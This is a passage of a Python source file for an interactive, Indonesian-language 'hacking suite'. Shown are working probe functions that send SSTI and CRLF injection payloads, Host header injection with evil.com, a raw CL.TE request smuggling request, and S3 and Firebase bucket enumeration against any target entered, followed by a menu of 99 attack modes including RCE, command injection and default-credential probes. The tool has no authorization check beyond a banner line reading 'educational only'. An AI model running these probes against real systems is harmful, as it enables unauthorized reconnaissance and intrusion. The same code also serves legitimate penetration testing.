    if title: print(f"  {C.CYAN}{C.BOLD}  Title:{C.RESET} {title.group(1).strip()[:100]}")
    for meta in re.findall(r'<meta[^>]+>', body, re.I):
        name = re.search(r'(?:name|property)=["\']([^"\']*)["\']', meta, re.I)
        content = re.search(r'content=["\']([^"\']*)["\']', meta, re.I)
        if name and content:
            n, c = name.group(1), content.group(1)[:80]
            sensitive = any(kw in n.lower() for kw in ["generator","author","version","framework"])
            col = C.YELLOW if sensitive else C.DIM
            print(f"  {col}  {n:<25}{C.RESET}: {c}")
            if sensitive:
                with results_lock:
                    results.append({"url":target,"code":code,"status":f"META: {n}={c}","size":size,"final_url":final,"label":"meta_scan"})

# ═══════════════════════════════════════════════════════════════════
#  WORDPRESS PLUGIN SCAN
# ═══════════════════════════════════════════════════════════════════
WP_PLUGINS = [
    "contact-form-7","woocommerce","yoast-seo","wordfence","akismet","elementor",
    "wpforms-lite","all-in-one-wp-security","really-simple-ssl","wp-super-cache",
    "w3-total-cache","wp-file-manager","duplicator","revslider","advanced-custom-fields",
    "buddypress","wp-mail-smtp","loginizer","limit-login-attempts-reloaded","updraftplus",
]

def run_wp_plugins(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[WP-PLUGIN] WordPress Plugin Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for plugin in WP_PLUGINS:
        url = target.rstrip("/") + f"/wp-content/plugins/{plugin}/"
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            col, _ = status_color(code)
            print(f"  {col}[{code}]{C.RESET} {C.BOLD}{plugin}{C.RESET}")
            found.append(plugin)
            rcode, _, _, _, rbody = probe(url+"readme.txt", timeout=timeout)
            if rcode == 200:
                ver = re.search(r'stable tag:\s*([0-9.]+)', rbody, re.I)
                if ver: print(f"       {C.YELLOW}v{ver.group(1)}{C.RESET}")
            with results_lock:
                results.append({"url":url,"code":code,"status":f"WP-PLUGIN: {plugin}","size":size,"final_url":final,"label":"wplugin"})
    if not found:
        print(f"  {C.DIM}Tidak ada plugin WordPress ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+] {len(found)} plugin ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  WORDPRESS THEME SCAN
# ═══════════════════════════════════════════════════════════════════
WP_THEMES = [
    "twentytwentyfour","twentytwentythree","twentytwentytwo","twentytwentyone","twentytwenty",
    "astra","oceanwp","generatepress","divi","flatsome","avada","neve","hello-elementor",
    "storefront","sydney","zakra","kadence","blocksy","porto","colormag",
]

def run_wp_themes(target, timeout=5):
    print(f"\n  {C.PINK}{C.BOLD}[WP-THEME] WordPress Theme Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if body:
        for t in list(set(re.findall(r'/wp-content/themes/([a-zA-Z0-9_-]+)/', body))):
            print(f"  {C.GREEN}[AKTIF]{C.RESET} {C.BOLD}{t}{C.RESET} {C.DIM}(dari source){C.RESET}")
            found.append(t)
    for theme in WP_THEMES:
        url = target.rstrip("/") + f"/wp-content/themes/{theme}/"
        tcode, tsize, _, _, _ = probe(url, timeout=timeout)
        if tcode and tcode not in (404, None):
            col, _ = status_color(tcode)
            print(f"  {col}[{tcode}]{C.RESET} {theme}")
            found.append(theme)
            with results_lock:
                results.append({"url":url,"code":tcode,"status":f"WP-THEME: {theme}","size":tsize,"final_url":url,"label":"wtheme"})
    if not found:
        print(f"  {C.DIM}Tidak ada tema WordPress ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+] {len(found)} tema ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  SSTI PROBE
# ═══════════════════════════════════════════════════════════════════
SSTI_TESTS = [("{{7*7}}","49"),("${7*7}","49"),("#{7*7}","49"),("<%= 7*7 %>","49"),("{{7*'7'}}","7777777")]
SSTI_PARAMS = ["?name=","?search=","?q=","?template=","?view=","?input="]

def run_ssti(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[SSTI] Server-Side Template Injection → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in SSTI_PARAMS:
        for payload, expected in SSTI_TESTS:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if expected in body:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}SSTI CONFIRMED! payload={payload}{C.RESET}")
                print(f"        URL: {url[:70]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"SSTI: {payload}","size":size,"final_url":final,"label":"ssti"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi SSTI ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} SSTI ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  CRLF INJECTION PROBE
# ═══════════════════════════════════════════════════════════════════
CRLF_PAYLOADS = ["%0d%0aX-Injected: CRLF-TEST","%0aX-Injected: CRLF-TEST","%0d%0aSet-Cookie: crlf=injected"]
CRLF_PARAMS = ["?url=","?redirect=","?next=","?page=","?path="]

def run_crlf(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[CRLF] CRLF Injection Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in CRLF_PARAMS:
        for payload in CRLF_PAYLOADS:
            url = target.rstrip("/") + param + payload
            try:
                r = SESSION.get(url, timeout=timeout, verify=False, allow_redirects=False)
                if "x-injected" in {k.lower() for k in r.headers} or "crlf=injected" in r.headers.get("Set-Cookie","").lower():
                    print(f"  {C.RED}[!]{C.RESET} {C.BOLD}CRLF INJECTED!{C.RESET} → {url[:70]}")
                    found.append(url)
                    with results_lock:
                        results.append({"url":url,"code":r.status_code,"status":"CRLF-INJECTED","size":0,"final_url":url,"label":"crlf"})
                    break
            except Exception:
                pass
    if not found:
        print(f"  {C.DIM}Tidak ada CRLF injection ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} CRLF injection ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  HOST HEADER INJECTION
# ═══════════════════════════════════════════════════════════════════
def run_host_header(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[HOST HDR] Host Header Injection → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for payload in ["evil.com","evil.com:80","evil.com:443"]:
        try:
            r = SESSION.get(target, timeout=timeout, verify=False, headers={"Host":payload}, allow_redirects=False)
            if "evil.com" in r.text.lower() or "evil.com" in r.headers.get("Location","").lower():
                print(f"  {C.RED}[!]{C.RESET} {C.BOLD}HOST HEADER REFLECTED!{C.RESET} payload: {payload}")
                found.append(payload)
                with results_lock:
                    results.append({"url":target,"code":r.status_code,"status":f"HOST-HDR-INJECT: {payload}","size":0,"final_url":target,"label":"host_hdr"})
            else:
                print(f"  {C.DIM}[-] Host: {payload} → {r.status_code}{C.RESET}")
        except Exception:
            pass
    if not found:
        print(f"\n  {C.DIM}Tidak ada host header injection ditemukan.{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  HTTP REQUEST SMUGGLING (BASIC)
# ═══════════════════════════════════════════════════════════════════
def run_http_smuggling(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[SMUGGLE] HTTP Request Smuggling Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    port = parsed.port or (443 if parsed.scheme=="https" else 80)
    cl_te = f"POST / HTTP/1.1\r\nHost: {host}\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG"
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.sendall(cl_te.encode())
        resp = s.recv(1024).decode(errors="ignore")
        s.close()
        if "400" in resp or "timeout" in resp.lower():
            print(f"  {C.YELLOW}[~]{C.RESET} CL.TE anomali: {resp[:50].strip()}")
        else:
            print(f"  {C.DIM}[-] CL.TE: {resp[:50].strip()}{C.RESET}")
    except Exception as e:
        print(f"  {C.DIM}[-] Error: {e}{C.RESET}")
    print(f"\n  {C.DIM}  Konfirmasi manual dengan Burp Suite / smuggler.py{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  S3 BUCKET ENUMERATION
# ═══════════════════════════════════════════════════════════════════
def run_s3_enum(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[S3] S3 Bucket Enumeration → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    parts = domain.split(".")
    brand = parts[0] if parts[0] != "www" else (parts[1] if len(parts)>1 else domain)
    variants = [brand,f"{brand}-backup",f"{brand}-dev",f"{brand}-prod",f"{brand}-data",
                f"{brand}-files",f"{brand}-static",f"{brand}-assets",f"{brand}-uploads",
                f"{brand}-media",f"{brand}-logs",f"s3-{brand}",f"{brand}-bucket"]
    found = []
    for bucket in variants:
        url = f"https://{bucket}.s3.amazonaws.com/"
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200:
            print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}PUBLIC BUCKET!{C.RESET} → {C.CYAN}{url}{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"S3-PUBLIC","size":size,"final_url":url,"label":"s3_enum"})
        elif code == 403:
            print(f"  {C.YELLOW}[403]{C.RESET} Ada tapi private → {bucket}")
            with results_lock:
                results.append({"url":url,"code":403,"status":"S3-EXISTS-PRIVATE","size":0,"final_url":url,"label":"s3_enum"})
        else:
            print(f"  {C.DIM}[-] {bucket}{C.RESET}")
    if not found:
        print(f"\n  {C.DIM}Tidak ada S3 bucket publik ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} S3 bucket PUBLIK!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  JWT TOKEN ANALYZER
# ═══════════════════════════════════════════════════════════════════
import base64 as _b64
import datetime as _dt

def run_jwt_scan(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[JWT] JWT Token Analyzer → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    jwt_pattern = r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+'
    tokens = list(set(re.findall(jwt_pattern, body+" "+str(hdrs))))
    if not tokens:
        print(f"  {C.DIM}Tidak ada JWT di response.{C.RESET}")
        manual = input(f"  {C.CYAN}  ➤ Paste JWT manual (Enter=skip): {C.RESET}").strip()
        if manual: tokens = [manual]
    for token in tokens[:3]:
        print(f"\n  {C.CYAN}[JWT]{C.RESET} {token[:60]}...")
        parts = token.split(".")
        if len(parts)==3:
            try:
                def dp(p):
                    p += "="*(4-len(p)%4)
                    return json.loads(_b64.urlsafe_b64decode(p).decode(errors="ignore"))
                hdr = dp(parts[0])
                pay = dp(parts[1])
                print(f"  {C.BOLD}  alg:{C.RESET} {C.YELLOW}{hdr.get('alg','?')}{C.RESET}", end="")
                print(f"  {C.RED}← NONE ALG!{C.RESET}" if hdr.get('alg')=="none" else "")
                for k,v in pay.items():
                    if k=='exp':
                        try:
                            exp = _dt.datetime.utcfromtimestamp(v)
                            expired = exp < _dt.datetime.utcnow()
                            flag = f"  {C.RED}EXPIRED!{C.RESET}" if expired else f"  {C.GREEN}valid{C.RESET}"
                            print(f"  {C.BOLD}  {k}:{C.RESET} {exp.strftime('%Y-%m-%d %H:%M UTC')}{flag}")
                        except: print(f"  {C.BOLD}  {k}:{C.RESET} {v}")
                    else:
                        print(f"  {C.BOLD}  {k}:{C.RESET} {C.DIM}{str(v)[:60]}{C.RESET}")
                with results_lock:
                    results.append({"url":target,"code":0,"status":f"JWT: alg={hdr.get('alg','?')}","size":0,"final_url":target,"label":"jwt_scan"})
            except Exception as e:
                print(f"  {C.RED}[!] Parse error: {e}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  GRAPHQL INTROSPECTION
# ═══════════════════════════════════════════════════════════════════
GQL_ENDPOINTS = ["/graphql","/api/graphql","/v1/graphql","/graphiql"]
GQL_QUERY = '{"query":"{__schema{types{name}}}"}'

def run_graphql(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[GraphQL] Introspection Test → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for ep in GQL_ENDPOINTS:
        url = target.rstrip("/") + ep
        try:
            r = SESSION.post(url, data=GQL_QUERY, headers={"Content-Type":"application/json"}, timeout=timeout, verify=False)
            if r.status_code==200 and "__schema" in r.text:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}INTROSPECTION AKTIF!{C.RESET} → {C.CYAN}{url}{C.RESET}")
                try:
                    types = r.json().get("data",{}).get("__schema",{}).get("types",[])
                    print(f"  {C.DIM}  Types: {', '.join([t['name'] for t in types[:8]])}{C.RESET}")
                except: pass
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":r.status_code,"status":"GRAPHQL-INTROSPECTION","size":len(r.content),"final_url":url,"label":"graphql_i"})
            elif r.status_code != 404:
                print(f"  {C.DIM}[{r.status_code}] {url}{C.RESET}")
        except Exception:
            pass
    if not found:
        print(f"  {C.DIM}Tidak ada GraphQL introspection aktif.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} introspection aktif!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  SPRING BOOT ACTUATOR SCAN
# ═══════════════════════════════════════════════════════════════════
ACTUATOR_ENDPOINTS = [
    "/actuator","/actuator/env","/actuator/health","/actuator/info",
    "/actuator/beans","/actuator/mappings","/actuator/heapdump",
    "/actuator/threaddump","/actuator/loggers","/actuator/metrics",
    "/actuator/trace","/actuator/httptrace","/manage","/manage/health","/manage/env",
]

def run_spring(target, timeout=5):
    print(f"\n  {C.GREEN}{C.BOLD}[SPRING] Spring Boot Actuator Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for ep in ACTUATOR_ENDPOINTS:
        url = target.rstrip("/") + ep
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            col, _ = status_color(code)
            sensitive = ep in ("/actuator/env","/actuator/heapdump","/actuator/mappings") and code==200
            flag = f"  {C.RED}← SENSITIVE!{C.RESET}" if sensitive else ""
            print(f"  {col}[{code}]{C.RESET} {url:<65}  {C.DIM}{size}B{C.RESET}{flag}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":f"ACTUATOR: {ep}","size":size,"final_url":final,"label":"spring"})
    if not found:
        print(f"  {C.DIM}Tidak ada actuator endpoint ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+] {len(found)} endpoint ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  FIREBASE MISCONFIGURATION
# ═══════════════════════════════════════════════════════════════════
def run_firebase(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[FIREBASE] Firebase Misconfiguration → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    parts = domain.split(".")
    brand = parts[0] if parts[0]!="www" else (parts[1] if len(parts)>1 else domain)
    fb_urls = [f"https://{brand}.firebaseio.com/.json",
               f"https://{brand}-default-rtdb.firebaseio.com/.json",
               f"https://{brand}-prod.firebaseio.com/.json",
               f"https://{brand}app.firebaseio.com/.json"]
    found = []
    for url in fb_urls:
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code==200 and body and body.strip() not in ("null","{}","[]",""):
            print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}FIREBASE TERBUKA!{C.RESET} → {C.CYAN}{url}{C.RESET}")
            print(f"       Data: {C.DIM}{body[:100]}{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"FIREBASE-OPEN","size":size,"final_url":url,"label":"firebase"})
        elif code==200:
            print(f"  {C.YELLOW}[200]{C.RESET} {url}  {C.DIM}(null/empty){C.RESET}")
        elif code in (401,403):
            print(f"  {C.GREEN}[{code}]{C.RESET} {url}  {C.DIM}(ada rules — aman){C.RESET}")
        else:
            print(f"  {C.DIM}[-] {url} → {code}{C.RESET}")
    if not found:
        print(f"\n  {C.DIM}Tidak ada Firebase terbuka.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} Firebase database TERBUKA!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  IMAGE HIDDEN SCANNER
# ═══════════════════════════════════════════════════════════════════
def run_img_scan(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[IMG] Hidden Image Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if not body:
        print(f"  {C.RED}[!] Tidak bisa akses target{C.RESET}"); return
    imgs = re.findall(r'<img[^>]+src=["\']([^"\']+)["\']', body, re.I)
    hidden_pats = ["hidden","display:none","visibility:hidden","opacity:0","width:0","height:0"]
    hidden = []
    for tag in re.findall(r'<img[^>]+>', body, re.I):
        if any(p in tag.lower() for p in hidden_pats):
            src = re.search(r'src=["\']([^"\']*)["\']', tag, re.I)
            if src:
                print(f"  {C.YELLOW}[HIDDEN]{C.RESET} {src.group(1)}")
                hidden.append(src.group(1))
    print(f"  {C.DIM}Total gambar: {len(imgs)}{C.RESET}")
    for i, src in enumerate(imgs[:20], 1):
        print(f"  {C.DIM}[{i}] {src[:70]}{C.RESET}")
        with results_lock:
            results.append({"url":src,"code":0,"status":"IMG-FOUND","size":0,"final_url":src,"label":"img_scan"})
    if hidden:
        print(f"\n  {C.YELLOW}[!] {len(hidden)} gambar tersembunyi!{C.RESET}")

# ╔═══════════════════════════════════════════════════════════════════╗
#  BANNER UTAMA
# ╚═══════════════════════════════════════════════════════════════════╝
MAIN_BANNER = f"""
{C.CYAN}{C.BOLD}
  ██████╗  ██████╗    ████████╗ ██████╗  ██████╗ ██╗     
  ██╔══██╗██╔════╝       ██╔══╝██╔═══██╗██╔═══██╗██║     
  ██████╔╝██║            ██║   ██║   ██║██║   ██║██║     
  ██╔══██╗██║            ██║   ██║   ██║██║   ██║██║     
  ██║  ██║╚██████╗       ██║   ╚██████╔╝╚██████╔╝███████╗
  ╚═╝  ╚═╝ ╚═════╝       ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝
{C.RESET}{C.DIM}              v3.0 — Interactive Hacking Suite{C.RESET}
{C.DIM}        coded with 🔥  |  use responsibly  |  educational only{C.RESET}
"""

# ╔═══════════════════════════════════════════════════════════════════╗
#  MENU UTAMA
# ╚═══════════════════════════════════════════════════════════════════╝
def main_menu():
    clear()
    print(MAIN_BANNER)
    print(f"  {C.CYAN}{'═'*55}{C.RESET}")
    print(f"  {C.BOLD}  PILIH KATEGORI{C.RESET}")
    print(f"  {C.CYAN}{'═'*55}{C.RESET}\n")
    print(f"  {C.RED}{C.BOLD}  [ 1 ]  🐛  BUG HUNTER{C.RESET}")
    print(f"  {C.DIM}         Recon & vulnerability scanning tools{C.RESET}\n")
    print(f"  {C.PURPLE}{C.BOLD}  [ 2 ]  🎨  STYLE{C.RESET}")
    print(f"  {C.DIM}         Image & text transformation tools{C.RESET}\n")
    print(f"  {C.YELLOW}{C.BOLD}  [ 3 ]  📥  DOWNLOAD{C.RESET}")
    print(f"  {C.DIM}         Download file, gambar, video, dokumen{C.RESET}\n")
    print(f"  {C.TEAL}{C.BOLD}  [ 4 ]  🌐  NETWORK{C.RESET}")
    print(f"  {C.DIM}         Monitor WiFi, test jaringan, analisis net{C.RESET}\n")
    print(f"  {C.DIM}  [ 0 ]  ❌  KELUAR{C.RESET}\n")
    print(f"  {C.CYAN}{'═'*55}{C.RESET}")

# ╔═══════════════════════════════════════════════════════════════════╗
#  KATEGORI 1: BUG HUNTER
# ╚═══════════════════════════════════════════════════════════════════╝
BUG_MODES = {
    # ── Recon & Discovery ──
    "1":  ("dir",        "📁 Directory Brute-force",        "Cari direktori tersembunyi"),
    "2":  ("file",       "📄 Sensitive File Hunting",       "Cari file sensitif (.env, config, dll)"),
    "3":  ("sub",        "🌐 Subdomain Enumeration",        "Enumerate subdomain target"),
    "4":  ("api",        "🔌 API Endpoint Discovery",       "Temukan endpoint API & GraphQL"),
    "5":  ("backup",     "💾 Backup File Hunting",          "Cari file backup & arsip"),
    "6":  ("vuln",       "⚠️  Vulnerability Path Scan",     "Scan path LFI, SSRF, RCE, dll"),
    "7":  ("params",     "🔎 Parameter Fuzzing",             "Fuzz parameter debug/admin"),
    "8":  ("headers",    "🛡  Security Header Analysis",    "Analisis HTTP security headers"),
    "9":  ("tech",       "🔧 Technology Fingerprinting",    "Deteksi teknologi web target"),
    "10": ("ports",      "🔌 Port Scanning",                "Scan port umum target"),
    # ── Active Scanning ──
    "11": ("sqli",       "💉 SQL Injection Probe",          "Probe titik injeksi SQL"),
    "12": ("xss",        "🔥 XSS Probe",                    "Probe reflected XSS di parameter"),
    "13": ("lfi",        "📂 LFI / Path Traversal",         "Uji Local File Inclusion"),
    "14": ("ssrf",       "🌍 SSRF Probe",                   "Uji Server-Side Request Forgery"),
    "15": ("rce",        "💣 RCE Probe",                    "Uji Remote Code Execution"),
    "16": ("openredir",  "↗️  Open Redirect Probe",         "Cari celah open redirect"),
    "17": ("xxe",        "📋 XXE Probe",                    "Probe XML External Entity"),
    "18": ("idor",       "🔑 IDOR Probe",                   "Probe Insecure Direct Object Reference"),
    "19": ("upload",     "📤 File Upload Scan",             "Cari endpoint upload file"),
    "20": ("login_bf",   "🔓 Login Panel Finder",           "Temukan halaman login/admin"),
    # ── Info Gathering ──
    "21": ("whois",      "🌐 WHOIS Lookup",                 "Info domain: registrar, tanggal, dll"),
    "22": ("dns",        "📡 DNS Records Lookup",           "Ambil semua record DNS target"),
    "23": ("ip_info",    "📍 IP Info & Geolocation",        "Info IP, ISP, lokasi, ASN"),
    "24": ("robots",     "🤖 Robots.txt & Sitemap",         "Baca robots.txt dan sitemap.xml"),
    "25": ("ssl",        "🔒 SSL/TLS Certificate Info",     "Cek sertifikat SSL target"),
    "26": ("http_meth",  "🛠  HTTP Methods Scan",           "Cek method berbahaya: PUT, DELETE, dll"),
    "27": ("cors",       "🌐 CORS Misconfiguration",        "Deteksi CORS yang salah konfigurasi"),
    "28": ("cookie",     "🍪 Cookie Security Audit",        "Analisis flag cookie: HttpOnly, Secure"),
    "29": ("redirect",   "↪️  Redirect Chain Tracer",       "Trace chain redirect URL"),
    "30": ("waf",        "🧱 WAF Detection",                "Deteksi Web Application Firewall"),
    # ── Wordlist / Brute ──
    "31": ("vhost",      "🏠 Virtual Host Bruteforce",      "Brute vhost dengan wordlist"),
    "32": ("js_scan",    "📜 JavaScript File Scanner",      "Temukan & analisis file .js"),
    "33": ("email_leak", "📧 Email Leak Finder",            "Cari email yang bocor di halaman web"),
    "34": ("comment",    "💬 HTML Comment Scanner",         "Cari komentar sensitif di source HTML"),
    "35": ("form_scan",  "📝 Form & Input Scanner",         "Temukan semua form & input di halaman"),
    "36": ("link_scan",  "🔗 External Link Scanner",        "Kumpulkan semua link dari halaman"),
    "37": ("img_scan",   "🖼  Hidden Image Scanner",         "Temukan gambar tersembunyi di halaman"),
    "38": ("meta_scan",  "🏷  Meta Tag Scanner",            "Baca meta tag dari halaman target"),
    "39": ("wplugin",    "🔌 WordPress Plugin Scan",        "Deteksi plugin WordPress yang terpasang"),
    "40": ("wtheme",     "🎨 WordPress Theme Scan",         "Deteksi tema WordPress aktif"),
    # ── Exploit / Payload ──
    "41": ("ssti",       "🧪 SSTI Probe",                   "Probe Server-Side Template Injection"),
    "42": ("crlf",       "↵  CRLF Injection Probe",        "Probe CRLF / HTTP Response Splitting"),
    "43": ("host_hdr",   "🏷  Host Header Injection",       "Probe injeksi Host header"),
    "44": ("http_smugg", "📦 HTTP Request Smuggling Probe", "Probe HTTP request smuggling dasar"),
    "45": ("s3_enum",    "☁️  S3 Bucket Enumeration",       "Cari S3 bucket publik milik target"),
    "46": ("jwt_scan",   "🎫 JWT Token Analyzer",           "Analisis keamanan JWT token"),
    "47": ("graphql_i",  "🔮 GraphQL Introspection",        "Uji introspection GraphQL aktif/tidak"),
    "48": ("spring",     "🌱 Spring Boot Actuator Scan",    "Scan endpoint actuator Spring Boot"),
    "49": ("firebase",   "🔥 Firebase Misconfig Scan",      "Cek Firebase database publik"),
    "50": ("nuclei_sim", "🎯 Multi-Vuln Quick Scan",          "Scan cepat kombinasi vuln umum"),
    # ── Advanced Injection ──
    "51": ("nosqli",     "🍃 NoSQL Injection Probe",         "Probe injeksi NoSQL (MongoDB, dll)"),
    "52": ("ldapi",      "📂 LDAP Injection Probe",          "Probe injeksi LDAP"),
    "53": ("xpathi",     "🌲 XPath Injection Probe",         "Probe injeksi XPath"),
    "54": ("htmli",      "🏷  HTML Injection Probe",         "Probe injeksi HTML tag"),
    "55": ("cmdi",       "💻 Command Injection Probe",       "Probe OS command injection via param"),
    "56": ("tpli",       "📄 Blind SSTI Probe",              "Probe blind SSTI dengan time delay"),
    # ── Recon Lanjut ──
    "57": ("wayback",    "🕰  Wayback Machine Recon",        "Cari URL lama via Wayback Machine"),
    "58": ("cert_trans", "🔒 Certificate Transparency",      "Cari subdomain via cert transparency"),
    "59": ("favicon_hash","🎯 Favicon Hash Recon",           "Hash favicon untuk fingerprint server"),
    "60": ("asn_lookup", "🌐 ASN & IP Range Lookup",         "Cari ASN dan range IP organisasi"),
    "61": ("shodan_grab","🔍 Banner Grab",                   "Grab banner service dari port terbuka"),
    "62": ("tech_deep",  "🔬 Deep Tech Fingerprint",         "Fingerprint mendalam via response"),
    "63": ("github_dork","🐙 GitHub Dork",                   "Cari secret/config bocor di GitHub"),
    "64": ("google_dork","🔎 Google Dork Generator",         "Generate Google dork untuk target"),
    # ── Enumeration ──
    "65": ("user_enum",  "👤 Username Enumeration",          "Enumerate username via response diff"),
    "66": ("path_enum",  "📁 Deep Path Enumeration",         "Brute path dengan wordlist lebih dalam"),
    "67": ("ext_fuzz",   "🔎 Extension Fuzzing",             "Fuzz ekstensi file php,asp,bak,dll"),
    "68": ("api_ver",    "🔌 API Version Fuzzing",           "Coba semua versi API v1-v10"),
    "69": ("param_mine", "⛏  Parameter Mining",             "Temukan parameter tersembunyi"),
    "70": ("endpoint_fuzz","🎯 Endpoint Fuzzer",             "Fuzz endpoint dengan wordlist custom"),
    # ── Auth & Session ──
    "71": ("weak_pass",  "🔓 Weak Password Probe",           "Test password lemah di login page"),
    "72": ("default_cred","🗝  Default Credentials Scan",    "Test kredensial default admin:admin dll"),
    "73": ("token_leak", "💧 Token Leak Scanner",            "Cari token/key bocor di response"),
    "74": ("session_fix","🔑 Session Fixation Test",         "Test potensi session fixation"),
    "75": ("oauth_test", "🔐 OAuth Misconfiguration",        "Test kelemahan implementasi OAuth"),
    # ── File & Data ──
    "76": ("file_ext",   "📂 Sensitive Extension Hunt",      "Cari file .bak .old .swp dll"),
    "77": ("log_leak",   "📜 Log File Exposure",             "Cari file log yang terekspos"),
    "78": ("config_leak","⚙️  Config File Exposure",          "Cari config yang bocor ke publik"),
    "79": ("source_leak","💾 Source Code Leak",              "Cari .git .svn .hg folder bocor"),
    "80": ("secret_scan","🔐 Secret/Key Scanner",            "Scan secret key di halaman dan JS"),
    # ── Infrastructure ──
    "81": ("cloud_meta", "☁️  Cloud Metadata Probe",          "Probe cloud metadata AWS/GCP/Azure"),
    "82": ("docker_exp", "🐳 Docker API Exposure",           "Cek Docker API yang terekspos"),
    "83": ("k8s_exp",    "⚓ Kubernetes API Exposure",       "Cek Kubernetes endpoint terbuka"),
    "84": ("jenkins_exp","🔧 Jenkins Exposure Scan",         "Cari Jenkins yang terekspos"),
    "85": ("elastic_exp","🔍 Elasticsearch Exposure",        "Cek Elasticsearch terbuka"),
    # ── CMS Specific ──
    "86": ("wp_vuln",    "🔌 WordPress Vuln Scan",           "Scan vuln spesifik WordPress"),
    "87": ("drupal_scan","💧 Drupal Scan",                   "Fingerprint dan scan Drupal"),
    "88": ("joomla_scan","🔴 Joomla Scan",                   "Fingerprint dan scan Joomla"),
    "89": ("laravel_scan","🔴 Laravel Debug Scan",           "Cek Laravel debug mode dan .env"),
    "90": ("django_scan","🟢 Django Debug Scan",             "Cek Django debug mode aktif"),
    # ── Network & Protocol ──
    "91": ("tls_scan",   "🔒 TLS/SSL Deep Scan",            "Scan cipher lemah dan versi TLS lama"),
    "92": ("websocket",  "🔌 WebSocket Scan",               "Deteksi dan probe endpoint WebSocket"),
    "93": ("rate_limit",  "⏱  Rate Limit Test",              "Test apakah ada rate limiting"),
    "94": ("http2_check","⚡ HTTP/2 Check",                  "Cek dukungan HTTP/2 target"),
    "95": ("cache_poison","☠️  Cache Poisoning Probe",        "Test web cache poisoning"),
    # ── Misc & Advanced ──
    "96": ("subdomain_take","🎯 Subdomain Takeover Check",   "Cek potensi subdomain takeover"),
    "97": ("prototype",  "🧬 Prototype Pollution Probe",     "Probe prototype pollution JS"),
    "98": ("email_header","📧 Email Header Injection",       "Probe injeksi header email"),
    "99": ("smuggle_adv","📦 Advanced Smuggling",            "Probe HTTP smuggling TE.CL lanjutan"),
    # ── All ──
